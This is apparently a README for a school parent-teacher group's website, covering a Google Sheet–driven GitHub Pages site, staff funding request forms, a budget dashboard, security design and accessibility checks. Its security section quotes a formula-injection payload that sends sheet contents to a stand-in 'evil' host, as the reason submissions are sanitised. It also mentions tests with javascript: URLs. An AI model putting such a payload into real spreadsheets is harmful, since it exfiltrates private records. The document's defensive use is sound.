# CEPTA site — Marengo Union Elementary CSD #165

The public CEPTA page, a budget transparency dashboard, and the two staff
funding forms — hosted on GitHub Pages, driven by a Google Sheet. No one needs
Edlio access or Git access to keep it current.

```
                    Google Sheet (private)
                   ┌──────────┴──────────┐
  volunteers edit  │                     │  submissions land here
   content tabs    │                     │  (Requests / Claims tabs)
                   ▼                     ▲
       Apps Script deployment A    deployment B
       public read-only JSON       staff request forms
       "Anyone"                    "Anyone within marengo165.org"
                   │                     ▲
                   ▼                     │ Google forces district sign-in
            GitHub Pages site ───────────┘
                   │
                   └──► linked from the Edlio CEPTA nav item
```

## Four tabs

| Tab | What it holds |
| --- | --- |
| **About CEPTA** | Officers, meetings, what CEPTA funds, fundraisers, contact |
| **Request Support** | The two staff forms and what happens after you submit |
| **Budget** | Income, spending, classroom dollar uptake, funded requests |
| **News & Events** | Upcoming events and posted updates |

Hash-routed (`#information`, `#request`, `#budget`, `#news`), so any tab can be
linked directly. With JavaScript off, every panel stays visible.

## The two staff forms

Built from the paper forms CEPTA uses today.

### Form 1 — Classroom Dollars

The $6-per-homeroom-student allocation. Captures name, school,
grade/department, homeroom count and receipt total, plus the two attestations
the paper form prints as rules: receipts cover only the claimed items, and this
is the teacher's only claim this year.

The form computes the allocation live (`students × $6`) and tells the teacher
where they stand — how much is left unclaimed, or by how much their receipts
exceed the allocation. **Reimbursement is capped at the allocation**, computed
server-side, so an over-claim can't be logged at the wrong figure.

Logged to the **Classroom Dollar Claims** tab with `Date Paid` and
`Check Number` columns left empty for the Treasurer, mirroring the
"FOR CEPTA USE" box on the paper form.

### Form 2 — Staff Financial Request

Everything else. Captures name, school, grade/department, item, vendor, link,
price, quantity, students benefiting, and what the money is for. Also:

- **Classroom dollars first.** A required question asks whether the teacher has
  used theirs, enforcing the rule the paper form states in its header.
- **If approved**, the teacher picks whether CEPTA buys directly or they buy and
  claim reimbursement — same choice as the paper form.
- **Don't buy first.** The warning that purchases made before approval aren't
  guaranteed appears on the form, not just in the instructions.

### Principal's signature — what replaced it

A website cannot collect a wet signature, so the form captures the principal's
**name and email**, plus a required attestation that they have approved it. The
submission email then **copies the principal**, with the teacher as reply-to.

A reply-all from the principal becomes a timestamped approval record in the
thread — arguably stronger evidence than a signature on a sheet of paper, since
it's attributable to a district mailbox. **Confirm this satisfies CEPTA before
you go live.** If they want a true signature, the alternative is attaching a
signed scan, which means adding Drive upload scope to the script.

## Verification, not honor-system

A form on a static page cannot verify who fills it in. An "enter your district
email" field is honor-system.

So the forms are served by Apps Script, deployed to your Workspace domain.
Google handles sign-in, and the script reads the submitter from the session
(`Session.getActiveUser()`), never from the browser payload. `submitRequest()`
re-checks the domain on **every** submission regardless of which deployment
served the page, so the public feed deployment cannot be used to file one.

The teacher still types their name, building and grade — sign-in proves *who
they are*, it doesn't know which classroom they teach.

## Files

| Path | What it is |
| --- | --- |
| `index.html` | The whole public site. Inline styles and script; no build step. |
| `data.json` | Reference copy of the feed shape. Not fetched at runtime. |
| `apps-script/Code.gs` | Feed, sheet setup, both request handlers, notifications. |
| `apps-script/TicketForm.html` | Both staff forms with the type chooser. |

## Setup

### 1. Sheet and script

1. Create a Google Sheet in the district Workspace — **CEPTA Website Content**.
2. **Extensions → Apps Script.** Replace the starter code with `apps-script/Code.gs`.
3. **File → New → HTML file**, name it exactly `TicketForm`, paste in
   `apps-script/TicketForm.html`.
4. Run `setupSheet()` once and approve the prompt. It builds every tab and seeds it.
5. Reload the Sheet — a **CEPTA Website** menu appears.

### 2. Deployment A — public feed

**Deploy → New deployment → Web app** · Execute as **Me** · Access **Anyone**

Copy the `/exec` URL. It exposes only what the public page already displays.

### 3. Deployment B — staff forms

**Deploy → New deployment → Web app** (a second, separate deployment)
Execute as **Me** · Access **Anyone within Marengo Union Elementary CSD #165**

Copy that `/exec` URL and **append `?page=request`**:

```
https://script.google.com/a/macros/marengo165.org/s/AKfy.../exec?page=request
```

Execute-as-**Me** matters: it lets the script write to the Sheet and send mail
without every teacher needing access to either.

### 4. Wire the URLs in

In `index.html`:

```js
var ENDPOINT    = "";   // deployment A /exec
var REQUEST_URL = "";   // deployment B /exec?page=request
```

`REQUEST_URL` can instead be set in the Sheet's **Settings** tab under
`requestUrl`, so the link can change without a commit. The page appends
`&type=classroom` or `&type=funding` to open the right form directly.

### 5. GitHub Pages

**Settings → Pages → Deploy from a branch**, branch `main`, folder `/ (root)`.

### 6. Link from Edlio

Point **More → CEPTA** at the Pages URL. Keep the label "CEPTA".

### 7. Optional — district subdomain

1. DNS `CNAME`: `cepta.marengo165.org` → `<owner>.github.io`
2. A `CNAME` file at the repo root containing `cepta.marengo165.org`
3. **Settings → Pages → Custom domain**, then **Enforce HTTPS**

## The sheet tabs

Volunteers open the Sheet and type. Changes appear within five minutes, or
immediately via **CEPTA Website → Publish changes now**.

| Tab | Controls |
| --- | --- |
| Settings | Headline, intro, contact addresses, form URL, budget settings |
| Schools | The three buildings and their color coding |
| Quick Facts | The four-item strip under the headline |
| Officers | Names and roles. `Featured = yes` is the large card. |
| Meetings | Dates and times. **`YYYY-MM-DD`.** |
| Events | News & Events calendar. **`YYYY-MM-DD`.** |
| Updates | The "What's new" posts |
| What We Fund | The list of things CEPTA pays for |
| Fundraisers | Name, description, school. Blank school = district-wide. |
| New Here Panel | The "New here?" paragraphs |
| Budget Income | Source, amount — drives "Where it came from" |
| Budget Spending | Category, amount, school — drives "Where it went" |
| Classroom Dollar Allocation | Students and claimed-to-date per building |
| Funded Requests | The approved-requests table |
| **Requests** | **Output.** Form 2 submissions. |
| **Classroom Dollar Claims** | **Output.** Form 1 submissions. |

Past meetings and events drop off the site automatically, so old rows can stay
as a record.

## The budget tab is hidden until the figures are real

The Budget tab does not appear in the navigation at all while
`budgetStatus` in the Settings tab is anything other than `live`. The tab
button is hidden, the panel is unreachable, and `#budget` deep links fall back
to About — so the seeded example numbers are never shown to the public.

Set `budgetStatus` to `live` once the Treasurer's real figures are in the
Budget Income / Budget Spending tabs, and the tab appears on its own within
five minutes. No code change, no redeploy.

## The seeded budget figures are EXAMPLES

**The numbers currently on the Budget tab are invented placeholders.** They
exist so the layout can be reviewed, and the page says so in a visible notice.

Set `budgetStatus` to `live` in the Settings tab once the Treasurer has entered
real figures, and the notice disappears. **Do not link this tab publicly until
that is done** — placeholder dollar figures on a district page would be read as
real financial reporting.

Totals are computed from the rows, so Raised, Spent and Available always match
what's in the sheet. `budgetCarryover` adds last year's balance to Available.

## Security

### Trust boundaries

| Who | What they can do |
| --- | --- |
| Anonymous public | Read the feed. Cannot submit — `submitRequest()` rejects any session outside the domain, whichever deployment served the page. |
| District staff (`@marengo165.org`) | File both forms. Identity comes from the Google session, never the payload. |
| Sheet editors | Change everything the public page displays, and read every submission. **This is the real control surface — manage access to the Sheet accordingly.** |

### What is defended, and how

- **Identity cannot be spoofed.** The submitter is read from
  `Session.getActiveUser()`. Nothing the browser sends is trusted for identity.
  The domain check is anchored on `@` + domain, so `notmarengo165.org` and
  `marengo165.org.evil.com` both fail.
- **Spreadsheet formula injection is neutralised.** Sheets executes a cell
  starting with `=`, `+`, `-`, `@`, tab or CR. Every submitted string is passed
  through `safeCell_()`, which prefixes those with an apostrophe. Without it, a
  teacher could file `=IMPORTXML("https://evil/?d="&A1)` in a free-text field
  and exfiltrate the sheet the moment an officer opened the tab.
- **The principal CC cannot be redirected off-domain.** The principal's address
  must be `@marengo165.org`. It was previously only format-checked, which let a
  submitter copy the full request to any address they typed.
- **Reply-to cannot be forged.** A non-address in the contact field falls back
  to the verified district address and is shown in the email body instead of
  the header.
- **Links from the sheet cannot execute script.** Values reaching an `href` go
  through `safeUrl()`, which accepts only `http(s)`. A `javascript:` URL in
  `facebookUrl` or `requestUrl` is dropped rather than rendered. All
  interpolated text is HTML-escaped, verified against a hostile feed.
- **Submitted data is never published.** The public feed reads only content
  tabs. It never touches `Requests` or `Classroom Dollar Claims`.
- **Ticket numbering is lock-serialised**, so simultaneous submissions cannot
  collide on a number.

### Residual risks — accepted, not solved

- **Sheet access is the keys to the kingdom.** Anyone who can edit the Sheet can
  change the public page and read every submission. Keep the editor list short.
- **No submission throttle.** An authenticated teacher could submit repeatedly.
  Every row is attributable, so this is noise rather than a breach, but there is
  no rate limit.
- **Mail quota.** `MailApp` is capped per day (1,500 on Workspace). A burst past
  the cap fails the notification — the row is still written and the submitter is
  told the ticket number, so nothing is lost.
- **Google holds the auth.** If Workspace SSO is down, nobody can submit.

## Troubleshooting

**`Uncaught ReferenceError: google is not defined`**

`google.script.run` is injected by Apps Script's HtmlService. It does not exist
if the page is opened any other way, so this appears when `TicketForm.html` is
opened directly from disk or served as a static file.

The form now detects this and shows a **Preview mode** banner with submit
disabled, instead of throwing. Layout, navigation, validation and the live
allocation/total math all still work, so the file is safe to preview locally.

To use it for real, open the deployment B `/exec?page=request` URL.

If you see this *at the real `/exec` URL*, check in order:

1. The HTML file in the Apps Script project is named exactly `TicketForm`
   (no `.html`) — `createTemplateFromFile('TicketForm')` fails otherwise.
2. You opened the `/exec` URL, not `/dev`, and not a Drive preview of the file.
3. The deployment was re-published after the last code change. Apps Script
   serves the last deployed version, not the editor's current state.

## Decisions worth your review

- **Requests go to `cepta165@gmail.com`** — the CEPTA inbox, as decided.
  `requestEmail` in the Settings tab controls it, and `requestEmailClassroom`
  can route classroom dollar claims to a different inbox if CEPTA ever wants
  them separated. Note for the record: submissions carry staff names, dollar
  amounts, justifications and principal approvals, so whoever holds that inbox
  holds those records.
- **Two tabs now accumulate records**, including principal approvals. Decide who
  holds edit access to the Sheet and how long rows are kept.
- **Principal approval by email CC** replaces the wet signature — confirm that
  satisfies CEPTA.
- **`ALLOWED_DOMAIN`** is `marengo165.org` at the top of `Code.gs`.
- **`CLASSROOM_RATE`** is `6`. One constant if the amount changes.
- **Meeting dates** are the fourth Tuesdays matching the board's posted 2026–27
  pattern (Aug 25, Sep 22, Oct 27). Confirm against the official calendar.
- **Treasurer's surname** is "Amy While" from the old page. Looks like a typo.
- **The president's cell number** was deliberately left off.
- **What CEPTA stands for** — if there's an official expansion, add it to `tagline`.

## Accessibility

Semantic landmarks, skip link, ARIA tab semantics with arrow-key navigation,
visible focus styles, `prefers-reduced-motion`, light/dark support. Form errors
are tied to their fields; live totals announce via `aria-live`.

The three school colors were **re-stepped and validated** for colorblind
separation. The previous clay/gold pair was ΔE 1.9 apart under deuteranopia and
9.5 in normal vision — effectively indistinguishable. The current set
(`#c2410c` / `#15803d` / `#0369a1` light, `#ea580c` / `#16a34a` / `#3b82f6`
dark) passes lightness band, chroma floor, CVD separation, normal-vision floor
and contrast in both modes. Colors are always paired with a text label anyway.

### Audit results

Audited with a WCAG 2.1 contrast/semantics pass across all four tabs and both
staff forms, in light and dark mode: **0 errors, 0 warnings.**

- 340 text nodes contrast-checked per theme against their real composited
  background; all meet 4.5:1, or 3:1 where the text qualifies as large
- `<main>` landmark, one `<h1>`, no skipped heading levels
- Every form control has an associated label
- Every link and button has an accessible name
- Every `aria-controls` / `aria-labelledby` resolves to a real element
- Tab count matches panel count, with exactly one `aria-selected="true"`
- `lang` set, no duplicate ids, no positive `tabindex`
- Explicit `data-theme` toggle verified in both directions

Checks were written directly rather than run through axe-core, which couldn't
be installed in the build environment. Worth a confirming pass with your own
scanner, but nothing is outstanding that I can detect.

## Verified

- Renders completely with no network, no feed, and JavaScript disabled
- No horizontal scroll at 390px
- All four sections center identically (the facts strip previously had an inline
  `margin:0` overriding `.wrap`'s `margin:0 auto`, pinning it to the left)
- Tab routing, deep links and arrow-key navigation work
- Past dates prune correctly; empty state appears when none remain
- Domain check rejects `notmarengo165.org` and `marengo165.org.evil.com`
- Classroom claim: allocation `20 × $6 = $120`; receipts of `$145.50` cap the
  reimbursement at `$120`; under-allocation reimburses the actual amount
- Both attestations required; funding blocked without principal approval; an
  invalid principal email is rejected
- Ticket numbering is separate per form (`CEPTA-CD-…` / `CEPTA-REQ-…`), skips
  gaps, ignores prior-year rows, and is lock-serialized
- A `javascript:` URL in the link field is stripped before it reaches the sheet
- Principal and requester are both CC'd on funding requests
- Principal email rejected for `@gmail.com`, `notmarengo165.org` and
  `marengo165.org.evil.com`; accepted for a real district address
- Six spreadsheet-formula payloads (`=IMPORTXML`, `+`, `-`, `@SUM`, tab,
  `=HYPERLINK`) all stored as inert text with the original value preserved
- A junk reply-to falls back to the verified address; a valid one is honoured
- A hostile feed (script in every text field, `javascript:` in both URL fields)
  executed nothing in a real browser: zero injected elements, the Facebook link
  not rendered, the request button left disabled, and clicking it did nothing
